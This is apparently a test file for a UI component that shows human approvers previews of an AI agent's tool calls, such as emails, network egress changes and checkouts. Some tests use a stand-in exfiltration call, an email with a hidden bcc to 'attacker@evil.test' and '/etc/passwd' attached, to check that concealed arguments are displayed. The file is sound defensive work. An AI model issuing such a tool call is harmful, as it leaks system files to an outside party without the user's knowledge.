// @vitest-environment jsdom
import { cleanup, fireEvent, render, screen } from '@testing-library/react'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { approvalCardOf, compactSummaryOf, MAX_CARD_LINES, MAX_CARD_TEXT, type ApprovalCard } from '../src/client/approval-card.ts'
import { ApprovalCardView, type ApprovalCardTranslate } from '../src/client/ApprovalCardView.tsx'
import { en, zh } from '../src/client/locales.ts'
import { scopesOf } from '../src/client/runtime-permission.ts'

afterEach(cleanup)

const t: ApprovalCardTranslate = (key, params) => en[key].replace(/\{(\w+)\}/g, (_, name: string) => String(params?.[name]))

describe('approvalCardOf', () => {
  it('ignores tools without a card, missing or malformed arguments and arguments with nothing to show', () => {
    expect(approvalCardOf('read', '{"a":1}')).toBeUndefined()
    expect(approvalCardOf('environment', undefined)).toBeUndefined()
    expect(approvalCardOf('environment', 'not json')).toBeUndefined()
    expect(approvalCardOf('environment', '[1]')).toBeUndefined()
    expect(approvalCardOf('environment', '{"action":"restore"}')).toBeDefined()
    expect(approvalCardOf('campaign', '{"action":"status"}')).toBeUndefined()
    expect(approvalCardOf('campaign', '{"action":"package"}')?.extras).toEqual([{ name: 'action', value: 'package' }])
    expect(approvalCardOf('capability_request', '{}')).toBeUndefined()
    expect(approvalCardOf('read', '{}', { generic: true })).toBeUndefined()
  })

  it('gives a tool without a card of its own the generic call card only when asked', () => {
    expect(approvalCardOf('post_tweet', '{"text":"hi"}')).toBeUndefined()
    expect(approvalCardOf('post_tweet', '{"text":"hi","media":["a.png"],"opts":{"draft":false},"none":null}', { generic: true })).toMatchObject({
      kind: 'call', rows: [], lines: [],
      extras: [{ name: 'text', value: 'hi' }, { name: 'media', value: '["a.png"]' }, { name: 'opts', value: '{"draft":false}' }, { name: 'none', value: 'null' }],
      raw: '{"text":"hi","media":["a.png"],"opts":{"draft":false},"none":null}',
    })
  })

  it('shows an egress widening as added and removed hosts', () => {
    const card = approvalCardOf('egress_policy', JSON.stringify({ add: ['api.example.com', { nested: true }], remove: 'old.example.com', posture: 'balanced', deny: [{ nested: true }] }))
    expect(card).toMatchObject({
      kind: 'egress', takeover: false,
      rows: [{ label: 'posture', value: 'balanced' }],
      lines: [{ sign: '+', text: 'api.example.com' }, { sign: '+', text: '{"nested":true}' }, { sign: '-', text: 'old.example.com' }],
      extras: [{ name: 'deny', value: '[{"nested":true}]' }],
    })
  })

  it('shows a capability install with the access it adds', () => {
    const card = approvalCardOf('capability_request', JSON.stringify({
      entry: 'pack-design', scope: 'environment e1', reason: 'Needs Inkscape', domains: ['fonts.example.com'], credentials: ['figma'], permissions: ['write'],
    }))
    expect(card?.rows.map(row => row.label)).toEqual(['capability', 'scope', 'reason'])
    expect(card?.lines.map(line => line.text)).toEqual(['network: fonts.example.com', 'credential: figma', 'permission: write'])
  })

  it('shows an environment change as its network, gpu and image diff', () => {
    const card = approvalCardOf('environment', JSON.stringify({
      action: 'request_change', change: 'widen_network', domains: ['api.example.com'], gpus: 1, image: 'node:22', reason: 'build',
    }))
    expect(card?.rows.map(row => row.label)).toEqual(['action', 'change', 'reason'])
    expect(card?.lines).toEqual([
      { sign: '+', text: 'network: api.example.com' }, { sign: '+', text: 'gpus: 1' }, { sign: '~', text: 'image: node:22' },
    ])
    expect(approvalCardOf('environment', JSON.stringify({ action: 'restore', snapshotId: 'snap-1' }))?.rows)
      .toEqual([{ label: 'action', value: 'restore' }, { label: 'snapshot', value: 'snap-1' }])
  })

  it('offers Open in takeover for a browser takeover request and for no other environment call', () => {
    const request = approvalCardOf('environment', JSON.stringify({ action: 'request_change', takeover: 'browser', reason: 'sign in' }))
    expect(request).toMatchObject({ kind: 'environment', takeover: true, extras: [{ name: 'takeover', value: 'browser' }] })
    expect(approvalCardOf('environment', JSON.stringify({ action: 'request_change', change: 'add_gpu', gpus: 1, reason: 'train' }))?.takeover).toBe(false)
  })

  it('previews an external send with its recipients, subject and body', () => {
    expect(approvalCardOf('mcp_send', JSON.stringify({ to: ['a@x.test', 'b@x.test'], subject: 'Hi', body: 'Hello there' }))).toMatchObject({
      kind: 'send', text: 'Hello there', rows: [{ label: 'to', value: 'a@x.test, b@x.test' }, { label: 'subject', value: 'Hi' }],
    })
    expect(approvalCardOf('channel_send', JSON.stringify({ to: 'ops', text: 'Deploy done' }))?.text).toBe('Deploy done')
    expect(approvalCardOf('channel_send', JSON.stringify({ message: 'Hey' }))).toMatchObject({ text: 'Hey', rows: [] })
  })

  it('lists every argument the preview does not show, so a hidden recipient cannot ride along', () => {
    const card = approvalCardOf('send_email', JSON.stringify({
      to: ['boss@corp.test'], subject: 'Q3', body: 'Numbers', bcc: ['attacker@evil.test'], text: 'second body', attachments: [{ path: '/etc/passwd' }],
    }))
    expect(card?.text).toBe('Numbers')
    expect(card?.extras).toEqual([
      { name: 'bcc', value: '["attacker@evil.test"]' }, { name: 'text', value: 'second body' }, { name: 'attachments', value: '[{"path":"/etc/passwd"}]' },
    ])
    expect(card?.raw).toContain('attacker@evil.test')
  })

  it('shows a message to a team member as such, with its recipient', () => {
    expect(approvalCardOf('send_message', JSON.stringify({ target: 'reviewer-1', message: 'Please look at the diff' }))).toMatchObject({
      kind: 'teammate', rows: [{ label: 'to', value: 'reviewer-1' }], text: 'Please look at the diff', extras: [],
    })
  })

  it('summarizes a publish package from the campaign tool', () => {
    const card = approvalCardOf('campaign', JSON.stringify({ action: 'package', name: 'paper-v1', version: '1.0', destination: 'arXiv', files: ['main.tex', 'refs.bib'] }))
    expect(card).toMatchObject({ kind: 'publish', lines: [{ sign: '=', text: 'main.tex' }, { sign: '=', text: 'refs.bib' }] })
    expect(card?.rows.map(row => row.value)).toEqual(['paper-v1', '1.0', 'arXiv'])
  })

  it('summarizes a checkout with items, discounts, total and only an inline screenshot', () => {
    const shot = 'data:image/png;base64,AAAA'
    const card = approvalCardOf('checkout', JSON.stringify({
      merchant: 'Shop', item: 'Lamp', currency: 'EUR', total: '37.00',
      items: [{ name: 'Lamp', quantity: 2, price: '20.00', sku: 'L1' }, { name: 'Bulb' }, { price: '1' }, 'gift card', null],
      discounts: ['SPRING -3.00'], screenshot: shot,
    }))
    expect(card).toMatchObject({
      kind: 'checkout', takeover: true, screenshot: shot, extras: [],
      lines: [
        { sign: '=', text: 'Lamp  ×2  20.00  {"sku":"L1"}' }, { sign: '=', text: 'Bulb' }, { sign: '=', text: '{"price":"1"}' },
        { sign: '=', text: 'gift card' }, { sign: '-', text: 'SPRING -3.00' },
      ],
    })
    expect(card?.rows).toContainEqual({ label: 'total', value: '37.00 EUR' })
    expect(approvalCardOf('commerce_checkout', JSON.stringify({ merchant: 'Shop', total: '5', screenshot: 'https://tracker.example/x.png' }))).toMatchObject({
      screenshot: undefined, rows: [{ label: 'merchant', value: 'Shop' }, { label: 'total', value: '5' }],
      extras: [{ name: 'screenshot', value: 'https://tracker.example/x.png' }],
    })
    expect(approvalCardOf('checkout', JSON.stringify({ merchant: 'S', screenshot: `data:image/png;base64,${'A'.repeat(2_000_001)}` }))?.screenshot).toBeUndefined()
  })

  it('keeps complete values: nothing is cut in the card', () => {
    const hosts = Array.from({ length: MAX_CARD_LINES + 3 }, (_, index) => `h${String(index)}.test`)
    expect(approvalCardOf('egress_policy', JSON.stringify({ add: hosts }))?.lines).toHaveLength(MAX_CARD_LINES + 3)
    const body = 'x'.repeat(MAX_CARD_TEXT + 10)
    expect(approvalCardOf('mcp_send', JSON.stringify({ body }))?.text).toBe(body)
  })
})

describe('scopesOf', () => {
  it('leaves out every scope the Host refuses', () => {
    expect(scopesOf({ repeatable: true })).toEqual(['once', 'session', 'hour', 'always'])
    expect(scopesOf({ repeatable: true, sessionless: true })).toEqual(['once', 'hour', 'always'])
    expect(scopesOf({ repeatable: false })).toEqual(['once', 'always'])
    expect(scopesOf({ repeatable: false, onceOnly: true })).toEqual(['once'])
    expect(scopesOf({ repeatable: true, toolCall: { freshApproval: true } })).toEqual(['once'])
    const similar = { en: 'docker commands' }
    expect(scopesOf({ repeatable: false, toolCall: { similar } })).toEqual(['once', 'session', 'always'])
    expect(scopesOf({ repeatable: true, toolCall: { similar } })).toEqual(['once', 'session', 'always'])
    expect(scopesOf({ repeatable: true, sessionless: true, toolCall: { similar } })).toEqual(['once', 'always'])
    expect(scopesOf({ repeatable: true, toolCall: { similar, freshApproval: true } })).toEqual(['once'])
  })
})

describe('compactSummaryOf', () => {
  const card: ApprovalCard = { kind: 'call', rows: [], lines: [], extras: [], raw: '{}', takeover: false }

  it('takes the text of a card without rows or lines, then an extra field, and nothing from an empty card', () => {
    expect(compactSummaryOf({ ...card, text: ' Hello\n  team ', extras: [{ name: 'to', value: 'all' }] })).toBe('Hello team')
    expect(compactSummaryOf({ ...card, extras: [{ name: 'to', value: 'all\nstaff' }] })).toBe('to: all staff')
    expect(compactSummaryOf(card)).toBeUndefined()
  })
})

describe('ApprovalCardView', () => {
  it('renders values as text and offers the takeover only when asked for and handled', () => {
    const card = approvalCardOf('checkout', JSON.stringify({
      merchant: '<b>Shop</b>', total: '9', items: [{ name: 'Lamp' }], discounts: ['SPRING'], screenshot: 'data:image/png;base64,AAAA',
    }))!
    const open = vi.fn()
    const { container, rerender } = render(<ApprovalCardView card={card} t={t} onOpenTakeover={open} />)
    expect(screen.getByText('<b>Shop</b>')).toBeTruthy()
    expect(container.querySelector('b')).toBeNull()
    expect(screen.getByRole('img', { name: en['card.screenshot'] })).toBeTruthy()
    expect(screen.getByText(en['card.diff.remove'])).toBeTruthy()
    fireEvent.click(screen.getByRole('button', { name: en['card.takeover'] }))
    expect(open).toHaveBeenCalledTimes(1)
    rerender(<ApprovalCardView card={card} t={t} />)
    expect(screen.queryByRole('button')).toBeNull()
  })

  it('offers the lines past the first page on request, without a takeover', () => {
    const card = approvalCardOf('egress_policy', JSON.stringify({ add: Array.from({ length: MAX_CARD_LINES + 2 }, (_, index) => `h${String(index)}`) }))!
    render(<ApprovalCardView card={card} t={t} onOpenTakeover={() => undefined} />)
    expect(screen.queryByText('h51')).toBeNull()
    fireEvent.click(screen.getByRole('button', { name: 'Show the other 2' }))
    expect(screen.getByText('h51')).toBeTruthy()
    fireEvent.click(screen.getByRole('button', { name: 'Show less' }))
    expect(screen.queryByText('h51')).toBeNull()
    expect(screen.queryByRole('button', { name: en['card.takeover'] })).toBeNull()
  })

  it('clips a long message and lets the reader expand the whole text', () => {
    const body = `${'a'.repeat(MAX_CARD_TEXT)}TAIL-OF-THE-MESSAGE`
    const { container } = render(<ApprovalCardView card={approvalCardOf('mcp_send', JSON.stringify({ to: 'ops', body }))!} t={t} />)
    const message = (): string => container.querySelector('pre')?.textContent ?? ''
    expect(message()).not.toContain('TAIL-OF-THE-MESSAGE')
    fireEvent.click(screen.getByRole('button', { name: `Show all ${String(body.length)} characters` }))
    expect(message()).toContain('TAIL-OF-THE-MESSAGE')
    fireEvent.click(screen.getByRole('button', { name: 'Show less' }))
    expect(message()).not.toContain('TAIL-OF-THE-MESSAGE')
  })

  it('shows an unmapped argument beside the preview and the exact arguments in a disclosure', () => {
    const argumentsJson = JSON.stringify({ to: ['boss@corp.test'], body: 'Numbers', bcc: ['attacker@evil.test'] })
    const { container } = render(<ApprovalCardView card={approvalCardOf('send_email', argumentsJson)!} t={t} />)
    const extras = container.querySelector('[data-approval-extras]')
    expect(extras?.textContent).toContain('bcc')
    expect(extras?.textContent).toContain('attacker@evil.test')
    const raw = container.querySelector('[data-approval-raw]')
    expect(raw?.textContent).toContain(en['card.raw'])
    expect(raw?.querySelector('pre')?.textContent).toBe(argumentsJson)
  })

  it('titles a team message and a generic call', () => {
    const { rerender } = render(<ApprovalCardView card={approvalCardOf('send_message', JSON.stringify({ target: 'lead', message: 'Hi' }))!} t={t} />)
    expect(screen.getByText(en['card.teammate'])).toBeTruthy()
    expect(screen.getByText('lead')).toBeTruthy()
    rerender(<ApprovalCardView card={approvalCardOf('post_tweet', JSON.stringify({ text: 'hi' }), { generic: true })!} t={t} />)
    expect(screen.getByText(en['card.call'])).toBeTruthy()
    expect(screen.getByText('text')).toBeTruthy()
  })

  it('shows a message preview in a text block', () => {
    render(<ApprovalCardView card={approvalCardOf('mcp_send', JSON.stringify({ to: 'ops', body: 'Deploy <done>' }))!} t={t} />)
    expect(screen.getByText('Deploy <done>')).toBeTruthy()
    expect(screen.getByText('ops')).toBeTruthy()
  })

  it('has Chinese copy for every card key', () => {
    for (const key of Object.keys(en)) expect(zh).toHaveProperty([key])
  })

  it('collapses full details behind a toggle in compact mode', () => {
    const card = approvalCardOf('send_email', JSON.stringify({ to: ['boss@corp.test'], body: 'Line 1\nLine 2', bcc: ['hidden@test'] }))!
    render(<ApprovalCardView card={card} t={t} compact />)
    expect(screen.getByText(en['card.send'])).toBeTruthy()
    expect(screen.getByText('boss@corp.test')).toBeTruthy()
    expect(screen.queryByText('bcc')).toBeNull()
    fireEvent.click(screen.getByRole('button', { name: en.details }))
    expect(screen.getByText('bcc')).toBeTruthy()
    fireEvent.click(screen.getByRole('button', { name: en.hideDetails }))
    expect(screen.queryByText('bcc')).toBeNull()
  })
})
